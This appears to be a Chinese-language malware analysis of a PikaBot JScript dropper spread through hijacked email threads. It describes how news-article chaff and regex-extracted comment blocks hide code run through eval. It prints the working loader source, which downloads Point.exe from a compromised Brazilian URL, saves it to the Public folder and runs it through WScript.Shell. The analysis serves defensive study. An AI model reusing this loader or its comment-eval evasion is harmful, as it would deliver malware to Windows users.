# [sample] PikaBot 邮件线程劫持 JScript 样本（document_03.26.js · 黑海新闻注释藏载与巴西失陷站 Point.exe 拉取 · b26eea12）

* **攻击类型**：其他用户行为诱骗（Windows WSH JScript 投递脚本与多行块注释藏载执行 / Payload-Download Loader） · 利用带日期编号的文档风格文件名 `document_03.26.js` 诱导双击运行，在脚本主体填充大量英文地缘新闻报道及其字符反转文本作为注释噪声稀释特征，再通过正则表达式动态抽取全部 `/* ... */` 注释执行 `eval`，静默连接巴西失陷站点拉取 `.exe` 载荷落地运行
* **活跃时间与地区**：2024-03-26 首次捕获（MalwareBazaar 归档） · 面向 Windows 桌面端用户（原档案关联历史往来邮件线程劫持场景）；具体受害地区、感染数量与涉案金额未在公开样本档案中披露（注：载荷托管于巴西 `.com.br` 失陷域名站点）
* **涉事软件与样本**：
  * **诱饵载体文件名**：`document_03.26.js`（Windows WSH JScript 脚本，32,713 字节，无代码签名）
  * **恶意家族与归属标签**：`Pikabot` / `PikaBot-NewsChaff-JS`（MalwareBazaar 归档标签：`Pikabot`）
  * **注释稀释语料来源**：自由欧洲电台（Radio Free Europe/Radio Liberty）关于黑海刻赤海峡无人艇战况（`Magura V5`）的新闻报道文本及逐字符反转文本
  * **恶意下载端点（已去活）**：`hxxps://ingatecsus[.]com[.]br/assumendaipsam/Point[.]exe`（本地落地路径：`c:\users\public\vx.exe`）
  * **调用 COM 组件**：`Scripting.FileSystemObject`、`msxml2.xmlhttp`、`adodb.stream`、`wscript.shell`
  * **SHA-256**：`b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/PikaBot-NewsChaff-JS_b26eea12f033_b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/PikaBot-NewsChaff-JS_b26eea12f0335364.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以邮件线程劫持与日期文档命名伪装投递高噪声脚本

* **行为序列与强迫交互**：
  1. 依据原档案记录，攻击者通过劫持受害者历史往来邮件线程回复投递含密码保护的压缩包，内部释放伪装为日期文档样式的脚本 `document_03.26.js`（32,713 字节）。
  2. 为降低邮件安全网关和基于关键词密度与文件哈希的静态查杀命中率，脚本文件首部及主体穿插放置总计 6 个 `/* ... */` 块注释，其中 3 块塞入共计约 31.9 KB 的自由欧洲电台黑海刻赤海峡无人艇战况新闻报道文本（含一处全文倒序副本），使整份文件的可打印字符比例高达 0.994 且头部大段呈现纯新闻文本。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文与解压密码提示语（样本在文件层面以 `"document_03.26.js"` 进行文档主题与日期命名伪装）。

#### 阶段 2：用户双击触发 `wscript.exe` 并通过正则抽取注释块运行隐蔽代码

* **行为序列与强迫交互**：
  1. 受害者解压并双击运行 `document_03.26.js` 后，Windows 脚本宿主（`wscript.exe`）直接执行文件尾部的通用引导函数 `zy()` 后调用 `WScript.quit()` 结束进程。
  2. 函数 `zy()` 调用 `JJ()` 借助 `Scripting.FileSystemObject` 打开 `WScript.ScriptFullName` 读取脚本全文，随后通过正则 `/\/\*([\s\S]*?)\*\//g` 顺序遍历提取所有 6 个 `/* ... */` 块注释，并将捕获到的注释正文 `vO[1]` 直接送入 `try { eval(vO[1]); } catch(e){}` 块中解释执行。
  3. 当执行到第 1、3、5 块黑海新闻正文及其倒序字符串注释时，JScript 引擎触发语法错误，但异常被空 `catch(e){}` 静默吞掉；真正有效的载荷代码藏于第 2、4、6 块注释之中，从而按顺序完成提取与执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（脚本全程无任何弹窗、安装向导或密码输入框）。

#### 阶段 3：隐蔽注释代码块通过 `MSXML2.XMLHTTP` 与 `ADODB.Stream` 拉取 `Point.exe`

* **行为序列与强迫交互**：
  1. 正则匹配至第 2 块注释（332 字节）时，`eval` 实例化 `ActiveXObject("msxml2.xmlhttp")` 与 `ActiveXObject("adodb.stream")`，并声明本地落地路径 `c:\users\public\vx.exe`。
  2. 脚本向巴西失陷站点 `hxxps://ingatecsus[.]com[.]br/assumendaipsam/Point[.]exe` 发起同步 HTTP `GET` 请求；校验状态码为 `200` 后，将 `ADODB.Stream` 设为二进制模式（`Type = 1`），把响应体 `responsebody` 写入 `c:\users\public\vx.exe` 并关闭流对象。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：`WScript.Shell` 启动落盘可执行体并交棒二阶段载荷

* **行为序列与强迫交互**：
  1. 当正则遍历至第 4 块注释（48 字节）与第 6 块注释（15 字节）时，依次实例化 `ActiveXObject("wscript.shell")` 并执行 `Dr.run(SG)` 拉起 `c:\users\public\vx.exe` 运行，随后主逻辑执行 `WScript.quit()` 退出。
  2. 依据原档案与 MalwareBazaar 家族情报归属，远端下载的 `Point.exe` 进一步部署 `PikaBot` 核心载荷以开展内网持久化及后续勒索软件前置访问（注：本地归档实样为首跳 JScript 下载器，未包含远端 `Point.exe` 二进制本体）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **文件结构与多块注释分布（实样 `b26eea12...js`，32,713 字节）**：
  * 全脚本由 6 个 `/* ... */` 块注释与尾部自读取引导代码构成。其中 Comment #1（10,612 字符）与 Comment #5（10,612 字符）为黑海刻赤海峡俄军舰艇遭 `Magura V5` 无人艇袭击的新闻报道英文摘录，Comment #3（10,667 字符）为同一段新闻文本的逐字符倒序反转版本，三块合计占文件总长的 97.5% 以上。
  * 真正执行下载与运行逻辑的 3 段 JScript 语句拆散隐藏于 Comment #2（332 字节）、Comment #4（48 字节）与 Comment #6（15 字节）中，通过 `try { eval(vO[1]); } catch(e){}` 机制自动忽略新闻文本语法报错并执行有效代码。
* **隐蔽注释载荷与正则自提取框架（实测提取自本地 `.js` 样本）**：

```javascript
/* [Comment #1: 10,612 chars — Radio Free Europe Black Sea / Kerch Strait news chaff] */

/* [Comment #2: 332 bytes — Payload Downloader]
var SG = "c:\\users\\public\\vx.exe";
var bq = new ActiveXObject("msxml2.xmlhttp"), DY = new ActiveXObject("adodb.stream");
bq.open("GET", "https://ingatecsus.com.br/assumendaipsam/Point.exe", false);
bq.send();
if(bq.status === 200)
{
	DY.type = 1;
	DY.open();
	DY.write(bq.responsebody);
	DY.savetofile(SG);
	DY.close();
}
*/

/* [Comment #3: 10,667 chars — Character-reversed copy of the Black Sea news chaff] */

/* [Comment #4: 48 bytes]
var Dr = new ActiveXObject("wscript.shell");
*/

/* [Comment #5: 10,612 chars — Repeated Black Sea news chaff] */

/* [Comment #6: 15 bytes]
Dr.run(SG);
*/

function v1() { return(WScript.ScriptFullName); }
function JJ(Bo) {
	var ia = WScript.createObject("scripting.filesystemobject");
	var Vp = ia.opentextfile(v1(), 1);
	return(Vp.readall());
}
function zy() {
	var H9 = /\/\*([\s\S]*?)\*\//g;
	var vO;
	do {
		vO = H9.exec(JJ());
		if(vO) {
			try { eval(vO[1]); } catch(e){}
		}
	} while(vO);
}
zy();
WScript.quit();
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `PikaBot-NewsChaff-JS_b26eea12f0335364.js` 静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee/](https://bazaar.abuse.ch/sample/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee/)（来源池：`live_malwarebazaar`；原档案记录交付名 `document_03.26.js`）
  * **SHA-256**：`b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/PikaBot-NewsChaff-JS_b26eea12f033_b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/PikaBot-NewsChaff-JS_b26eea12f0335364.js`
  * **关联本地历史归档路径**：[b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b26eea12f0335364/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.js)；[b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b26eea12f0335364ffc49ecd7b04865d451f4f227724458ce1412cfd841350ee.zip)
